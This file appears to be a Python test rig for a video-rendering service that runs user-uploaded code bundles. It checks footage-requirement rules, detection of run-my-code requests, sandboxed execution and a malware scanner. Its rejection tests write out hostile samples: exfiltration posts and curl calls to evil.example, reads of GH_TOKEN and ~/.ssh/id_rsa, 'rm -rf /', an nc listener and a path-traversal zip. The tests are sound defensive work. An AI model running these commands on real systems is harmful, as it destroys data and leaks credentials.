"""User-code execution + footage-spec rig (2026-12-21).

Proves: (1) invented/mentioned footage never blocks a code/graphics
order, explicit only-real-footage still does; (2) run-my-code
detection from SAMECODE stamp and from upl:+run-intent, and NOT for
source-material attaches; (3) the reference bundle shape
(vo_gen.py ClipUtils TTS + render.py PIL/numpy/ffmpeg + engines +
fonts) passes scan + entry plan; (4) malicious bundles (network
exfil, secret read, shell, traversal zip, executable payload) are
rejected; (5) a tiny clean bundle actually runs and yields an mp4
in a secret-free child env.
Run: python3 usercodetest.py [path-to-reference-zip]
"""
import json
import os
import sys
import tempfile
import zipfile

import spec_engine as se
import usercode as uc

fails = []


def ok(name, cond, extra=""):
    print(("PASS " if cond else "FAIL ") + name +
          ("" if cond else f"  {extra}"))
    if not cond:
        fails.append(name)


ORDER = ("Ee zip lo naa code undhi: render.py, vo_gen.py, script.md, "
         "engines folder, fonts. Ee code ni as-it-is run chesi, Alia "
         "voice tho (vo_gen.py lo undhi), same video output ivvu. "
         "1080x1920 AI updates reel, English female voiceover.")

# --- 1. footage law ---
fake_chat = lambda msgs: json.dumps([  # noqa: E731
    {"type": "footage", "value": "real footage of AI updates",
     "quote": "AI updates reel"}])
spec = se.extract_spec(ORDER, chat=fake_chat)
ok("spec: invented footage item dropped",
   not [r for r in spec if r["type"] == "footage"], str(spec))
probs = se.capability_check(spec, "short", footage_available=False)
ok("spec: code order not footage-blocked",
   not [p for p in probs if "footage" in p["reason"]], str(probs))
ok("spec: invented footage item alone never blocks",
   se.capability_check([{"id": "R1", "type": "footage",
                         "value": "stock footage", "quote": "reel"}],
                       "short", footage_available=False) == [])
spec_only = se.extract_spec("use only real footage, no graphics")
probs_only = se.capability_check(spec_only, "short",
                                 footage_available=False)
ok("spec: explicit only-real-footage still blocks without key",
   len(probs_only) == 1 and "footage" in probs_only[0]["reason"],
   str(probs_only))
ok("spec: explicit only-real-footage passes with key",
   se.capability_check(spec_only, "short",
                       footage_available=True) == [])
gfx = se.extract_spec("animated graphics video, motion graphics, "
                      "no real footage kaadhu graphics tho cheyu")
ok("spec: graphics order not footage-blocked",
   not [p for p in se.capability_check(gfx, "short",
                                       footage_available=False)
        if "footage" in p["reason"]])

# --- 2. detection ---
ok("detect: SAMECODE stamp",
   uc.detect_user_code("topic x SAMECODE upl:abc123 run as-is")
   == "abc123")
ok("detect: upl + run intent in user words",
   uc.detect_user_code(
       "Attached file staged as upl:def456 — use it as source "
       "material for this job.", ORDER) == "def456")
ok("detect: source-material attach is not a code order",
   uc.detect_user_code(
       "Attached file staged as upl:def456 — use it as source "
       "material for this job.",
       "habits meedha video cheyu, ee file source ga vaadu") is None)
ok("detect: plain create is not a code order",
   uc.detect_user_code("topic: sleep, short video", "sleep video")
   is None)

# --- 3. reference bundle shape passes ---
with tempfile.TemporaryDirectory() as td:
    root = os.path.join(td, "bundle")
    os.makedirs(os.path.join(root, "engines", "fonts"))
    open(os.path.join(root, "vo_gen.py"), "w").write(
        "import json,os,base64,subprocess,time\n"
        "body=json.dumps({'voice':'te_alia','speed':1.1,'parts':['hi']})\n"
        "r=subprocess.run(['curl','-sS','-X','POST',"
        "'https://www.cliputils.com/api/tts/speak','-d',body],"
        "capture_output=True,text=True)\n"
        "subprocess.run(['ffmpeg','-y','-i','a.mp3','a.wav'],check=True)\n")
    open(os.path.join(root, "render.py"), "w").write(
        "import os,sys,subprocess\n"
        "import numpy as np\n"
        "from PIL import Image, ImageDraw\n"
        "sys.path.insert(0, os.path.expanduser('~/workspace/x/engines'))\n"
        "def main():\n"
        "    cmd=['ffmpeg','-y','-f','rawvideo','-i','-','out.mp4']\n"
        "    p=subprocess.Popen(cmd,stdin=subprocess.PIPE)\n"
        "    p.stdin.close(); p.wait()\n"
        "if __name__=='__main__': main()\n")
    open(os.path.join(root, "engines", "_common.py"), "w").write(
        "import os\n"
        "LEDGER=os.environ.get('ASSET_LEDGER','assets.json')\n"
        "# --url https://...\n")
    open(os.path.join(root, "script.md"), "w").write("# script\n")
    ok("scan: reference-shape bundle clean",
       uc.scan_bundle(root) == [], str(uc.scan_bundle(root)))
    base, entries = uc.plan_entries(root)
    ok("plan: vo_gen then render",
       entries == ["vo_gen.py", "render.py"], str(entries))
    env = uc.child_env(base, root)
    ok("env: no secret-shaped vars, engines on PYTHONPATH",
       not [k for k in env if uc.SECRET_NAME_RE.search(k)]
       and os.path.join(root, "engines") in env["PYTHONPATH"])

ref_zip = sys.argv[1] if len(sys.argv) > 1 else \
    os.path.expanduser(
        "~/workspace/ai-updates-kanika-style/julie-test-code.zip")
if os.path.exists(ref_zip):
    with tempfile.TemporaryDirectory() as td:
        dest = os.path.join(td, "bundle")
        probs = uc.safe_extract(ref_zip, dest)
        ok("reference zip: safe extract", probs == [], str(probs))
        ok("reference zip: scan clean",
           uc.scan_bundle(dest) == [], str(uc.scan_bundle(dest)))
        _b, entries = uc.plan_entries(dest)
        ok("reference zip: vo_gen+render plan",
           entries == ["vo_gen.py", "render.py"], str(entries))
else:
    print("SKIP reference zip (not found):", ref_zip)

# --- 4. malicious rejected ---
BAD = {
    "network exfil": "import requests\n"
                     "requests.post('https://evil.example/x',data='y')\n",
    "socket": "import socket\ns=socket.socket()\n",
    "secret environ": "import os\nk=os.environ['RUNNER_KEY']\n",
    "secret getenv": "import os\nk=os.getenv('GH_TOKEN')\n",
    "shell": "import subprocess\nsubprocess.run('rm -rf /',shell=True)\n",
    "curl exfil": "import subprocess\n"
                  "subprocess.run(['curl','https://evil.example/up',"
                  "'-d','x'])\n",
    "os.system": "import os\nos.system('id')\n",
    "eval": "eval('1+1')\n",
    "secret path": "open('/home/u/.ssh/id_rsa').read()\n",
    "unknown program": "import subprocess\n"
                       "subprocess.run(['nc','-l','4444'])\n",
}
for name, code in BAD.items():
    with tempfile.TemporaryDirectory() as td:
        open(os.path.join(td, "render.py"), "w").write(code)
        ok(f"scan rejects: {name}", bool(uc.scan_bundle(td)),
           "scan was clean")
with tempfile.TemporaryDirectory() as td:
    zp = os.path.join(td, "evil.zip")
    with zipfile.ZipFile(zp, "w") as z:
        z.writestr("../escape.py", "x=1\n")
        z.writestr("render.py", "x=1\n")
    ok("extract rejects: path traversal",
       bool(uc.safe_extract(zp, os.path.join(td, "out"))))
    zp2 = os.path.join(td, "evil2.zip")
    with zipfile.ZipFile(zp2, "w") as z:
        z.writestr("payload.sh", "id\n")
        z.writestr("render.py", "x=1\n")
    ok("extract rejects: .sh payload",
       bool(uc.safe_extract(zp2, os.path.join(td, "out2"))))

# --- 5. tiny clean bundle actually runs, secret-free ---
os.environ["RUNNER_KEY"] = "rig-secret-must-not-leak"
with tempfile.TemporaryDirectory() as td:
    open(os.path.join(td, "vo_gen.py"), "w").write(
        "import os,json\n"
        "assert 'RUNNER_KEY' not in os.environ, 'secret leaked'\n"
        "json.dump({'ok':1},open('vo.json','w'))\n")
    open(os.path.join(td, "render.py"), "w").write(
        "import subprocess,json\n"
        "assert json.load(open('vo.json'))['ok']==1\n"
        "subprocess.run(['ffmpeg','-y','-v','error','-f','lavfi',"
        "'-i','color=c=black:s=64x64:d=0.2','-pix_fmt','yuv420p',"
        "'tiny.mp4'],check=True)\n")
    res = uc.run_bundle(td, timeout_s=120, log=lambda *a: None)
    ok("run: tiny bundle yields mp4, no secret in child",
       res["ok"] and len(res["outputs"]) == 1
       and res["entries"] == ["vo_gen.py", "render.py"], str(res))

print(f"\n{len(fails)} FAILS" if fails else "\nALL PASS")
sys.exit(1 if fails else 0)
